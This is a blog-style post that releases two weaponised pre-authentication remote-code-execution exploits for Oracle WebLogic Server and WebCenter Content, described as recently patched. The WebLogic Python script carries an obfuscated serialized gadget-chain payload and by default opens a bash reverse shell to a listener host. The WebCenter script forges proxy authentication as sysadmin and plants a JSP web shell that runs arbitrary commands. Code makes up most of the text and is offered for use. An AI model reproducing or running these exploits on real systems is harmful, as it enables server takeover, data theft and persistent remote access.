<meta charset="utf-8">
<link rel="stylesheet" href="https://cdn.jsdelivr.net/npm/bootstrap@6.0.0-alpha.2/dist/css/bootstrap.min.css">
<link rel="stylesheet" href="/ic2/style.css">

<div class="container my-5">

[back to ic2](/ic2)

# Christmas: Oracle Fusion Middleware (Weblogic, WebCenter Content)


Hello all, 

In the spirit of Christmas, I'd like to release two ~~noday~~ (currently 1-day) exploits for Oracle WebLogic Server and Webcenter Content. Both lead to pre-auth RCE, with WCC relying on several logic bugs chained together (all have been patched since the November CSPU).

## WebLogic 14.1.2.0.0 Pre-auth RCE
This targets TCP port 7001 against wls-wsat's handling of WorkContexts. 

An unauthenticated attacker can send a crafted work:WorkContext SOAP header to any wsat endpoint and trigger deser.

The exploit chain uses a Coherence-based gadget chain to defeat JEP290.

The bug is pretty trivial. Incoming SOAPs can include the WorkContext SOAP hdr: `<work:WorkContext>DAT</work:WorkContext>` with namespace http://oracle.com/weblogic/soap/workarea/. The data in WorkContext is directly deserialized. Typically this is endgame right here, but Oracle implemented a pretty harsh filter. on top of JEP290, it had a pretty large blocklist. Luckily for us, the filter allows `com.tangosol.**`, with it only blocking arb method invocation classes such as `com.tangosol.internal.util.invoke`. This is typically meant to stop certain Coherence classes that let you instantiate them and have it load your bytecode. We bypass this using PriorityQueues.

1. use a PQ with Comparator as `com.tangosol.util.comparator.ExtractorComparator`
2. use Extractor `com.tangosol.util.extractor.IdentityExtractor`
3. build a JDK dynamic proxy that implements `Map$Entry` with handler as `weblogic.ejb.container.internal.RemoteBusinessIntfProxy`, target as `com.tangosol.net.topic.TopicPublisherException` and a nonpublic Coherence interface as the additional proxy interface: `com.tangosol.internal.net.metrics.Clock`
4. One more second proxy that implements `com.tangosol.io.Serializer` with handler `RemoteBusinessIntfProxy` and target set as a `SafeNamedCache` instance

we use the `Clock` so the generated interface is under `com.tangosol.**` because of how JDK proxying works (when you include a nonpub interface, the proxy class generated is UNDER the interfaces package)

Our gadget chain reaches `com.tangosol.net.topic.TopicPublisherException.getValue()`, which calls `ExternalizableHelper.fromBinary(f_binValue, f_serializer)` from Coherence. This bin value is a Coherence binary that has an ExternalizableLite stream, which, thanks to its type byte, doesn't go through JEP290. This eventually reaches Runtime.exec and we get RCE.

as you can tell the explanation is rushed. I will likely publish a more thorough breakdown on the gadget chain one day.

Exploit:
```py
# rel dec 25 26
import argparse
import base64
import re
import sys
import urllib.parse
import zlib

import requests

magic = """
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
""".strip()

placeholderstr = b"ROFLROFLROFL"
cmdlen = 256
targpath = "/wls-wsat/ParticipantPortType"


def constraints_makecmd(lhost, lport, custom):
    if custom is not None:
        cmd = custom
    else:
        cmd = f"bash -c 'bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'"

    encoded = cmd.encode("utf-8")
    if len(encoded) > cmdlen:
        raise SystemExit("too long")
    if b"\x00" in encoded or not encoded.isascii():
        raise SystemExit("err")
    return cmd


def makehdr(command):
    header = zlib.decompress(base64.b64decode(magic))
    placeholder = placeholderstr + b"Z" * (cmdlen - len(placeholderstr))
    count = header.count(placeholder)
    if count != 1:
        raise SystemExit(f"???")

    patched = command.encode("ascii").ljust(cmdlen, b" ")
    if len(patched) != cmdlen:
        raise SystemExit("badlen")
    return base64.b64encode(header.replace(placeholder, patched)).decode("ascii")


def soapmake(workcontext_b64, path):
    xmlpl = (
        "http://docs.oasis-open.org/ws-tx/wsat/2006/06"
        if path.rstrip("/").endswith("11")
        else "http://schemas.xmlsoap.org/ws/2004/10/wsat"
    )
    soap = f"""<?xml version="1.0" encoding="UTF-8"?>
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:work="http://oracle.com/weblogic/soap/workarea/">
  <soapenv:Header>
    <work:WorkContext>{workcontext_b64}</work:WorkContext>
  </soapenv:Header>
  <soapenv:Body>
    <wsat:Commit xmlns:wsat="{xmlpl}"/>
  </soapenv:Body>
</soapenv:Envelope>"""
    # print(soap)
    return soap.encode("utf-8")


def main():
    p = argparse.ArgumentParser(description="Coronal")
    p.add_argument("target", help="target")
    p.add_argument("--path", default=targpath, help=f"default: {targpath}")
    p.add_argument("--lhost", default="127.0.0.1", help="listener host")
    p.add_argument("--lport", type=int, default=4444, help="listener port")
    p.add_argument("--cmd", default=None, help="custom cmd")
    args = p.parse_args()

    command = constraints_makecmd(args.lhost, args.lport, args.cmd)
    chainhdr = makehdr(command)

    url = args.target
    if "://" not in url:
        url = "http://" + url
    gotpath = urllib.parse.urlparse(url).path or args.path
    body = soapmake(chainhdr, gotpath)

    print(f"* workctx hdr len {len(chainhdr)}")

    headers = {
        "Content-Type": "text/xml; charset=utf-8",
        "SOAPAction": '""',
        "User-Agent": "Mozilla/5.0",
        "Connection": "close",
    }

    try:
        resp = requests.post(
            url,
            data=body,
            headers=headers,
            verify=False,
        )
        print(f"* status {resp.status_code} {len(resp.content)}b")
    except requests.exceptions.RequestException as e:
        print(f"! {e}")

    print("* check for revshell")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```
## WebCenter Content 14.1.2.0.0 Pre-auth RCE chain

This chains a limited AFR that leaks a config to an auth bypass and a post-auth path traversal primitive. Again, I'm too lazy to explain this, but it works.
```py
# config leak -> proxy auth -> admin -> jsp
# rel dec 25 26
import argparse
import base64
import hashlib
from datetime import datetime, timedelta, timezone
from email.utils import format_datetime

import requests

requests.packages.urllib3.disable_warnings()

SHELL = "xd.jsp"
jspshell = f"""<%@ page import="java.io.*" %>
<%
String c = request.getParameter("cmd");
if (c != null) {{
  ProcessBuilder p = new ProcessBuilder("/bin/sh", "-c", c);
  p.redirectErrorStream(true);
  Process q = p.start();
  BufferedReader r = new BufferedReader(new InputStreamReader(q.getInputStream()));
  String line;
  while ((line = r.readLine()) != null) out.println(line);
}}
%>"""


def hda_rows(text, name):
    lines = text.splitlines()
    rows = []
    fields = []
    values = []
    active = False

    for line in lines:
        if line.startswith("@ResultSet "):
            if active and values:
                rows.extend(make_rows(fields, values))
            active = line.split(" ", 1)[1].strip() == name
            fields = []
            values = []
            continue
        if line.startswith("@"):
            if active and values:
                rows.extend(make_rows(fields, values))
            active = False
            continue
        if active:
            values.append(line)

    if active and values:
        rows.extend(make_rows(fields, values))
    return rows


def make_rows(fields, values):
    try:
        width = int(values[0])
    except ValueError:
        return []
    fields = values[1:1 + width]
    body = values[1 + width:]
    return [dict(zip(fields, body[i:i + width]))
            for i in range(0, len(body), width)
            if len(body[i:i + width]) == width]


def hash_pass(password, extra=""):
    digest = hashlib.sha256((password + extra).encode()).digest()
    return base64.b64encode(digest).decode()


def proxy_auth(row):
    name = row.get("pcName")
    password = row.get("pcPassword")
    encoding = row.get("pcPasswordEncoding", "")

    if not name or not password:
        return None

    if (encoding or "").upper() != "SHA256":
        password = hash_pass(password)

    expires = format_datetime(
        datetime.now(timezone.utc) + timedelta(minutes=5),
        usegmt=True,
    )
    password = hash_pass(password, expires)

    # build 
    value = "\n".join([
        "@Properties LocalData",
        f"name={name}",
        f"expires={expires}",
        "encoding=expires",
        f"password={password}",
        "hosts=*",
        "@end",
    ])
    return value.replace("\n", "\\n")


def buildidcurl(target):
    return target.rstrip("/").removesuffix("/cs") + "/cs/idcplg"


def getpaths(target, session, auth, path):
    response = session.get(
        buildidcurl(target),
        params={"IdcService": "LOAD_CONFIG_FILE", "ConfigFileName": path, "IsJava": "1"},
        headers=auth,
        timeout=30,
        verify=False,
    )
    return [line for line in response.text.splitlines() if line.startswith("/")]


def webrootsearcher(target, session, auth):
    # bro
    base = "/../../servers/UCM_server1/tmp/_WL_user/"
    for path in getpaths(target, session, auth, base):
        if path.rstrip("/").endswith("/cs"):
            app = path
            break
    else:
        raise RuntimeError("???")

    paths = getpaths(target, session, auth, app.rstrip("/") + "/")
    return paths[0].rstrip("/") if paths else app.rstrip("/")


def main():
    parser = argparse.ArgumentParser(description="oracle webcenter")
    parser.add_argument("target", help="base url")
    args = parser.parse_args()
    target = args.target.rstrip("/")

    session = requests.Session()
    leak = session.get(
        buildidcurl(target),
        params={
            "IdcService": "GET_POST_INSTALL_PAGE",
            "logDataDir": "../users/connections",
            "logFileName": "ConnectionsSecurityData",
            "msgResourceInclude": "std_debug_binder_script",
        },
        timeout=30,
        verify=False,
    )

    rows = hda_rows(leak.text, "ProxiedConnections")
    if not rows:
        print("! no conns found")
        return 1

    auth = None
    for row in rows:
        auth = proxy_auth(row)
        if auth:
            print(f"+ using {row.get('pcName')}")
            break

    if not auth:
        print("! nothing works")
        return 1

    headers = {
        "idcproxyauth": auth,
        "idcproxy-remote-user": "sysadmin",
    }

    data = session.get(
        buildidcurl(target),
        params={"IdcService": "GET_ALL_PROVIDERS", "IsJava": "1"},
        headers=headers,
        timeout=30,
        verify=False,
    )
    if "StatusCode=0" not in data.text:
        print("! proxy auth failed")
        return 1
    print("+ we are admin")

    webroot = webrootsearcher(target, session, headers)
    print(f"+ webroot: {webroot}")
    path = webroot + "/" + SHELL

    data = session.post(
        buildidcurl(target),
        params={"IdcService": "CREATE_CONFIG_FILE", "IsJava": "1"},
        data={"ConfigFileName": path},
        headers=headers,
        timeout=30,
        verify=False,
    )
    if "StatusCode=0" not in data.text:
        print("! create failed")
        return 1

    data = session.post(
        buildidcurl(target),
        params={"IdcService": "UPDATE_CONFIG_FILE", "IsJava": "1"},
        data={"ConfigFileName": path, "configFileInfo": jspshell},
        headers=headers,
        timeout=30,
        verify=False,
    )
    if "StatusCode=0" not in data.text:
        print("+ update failed")
        return 1

    print(f"+ webshell {path}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
```
</div>
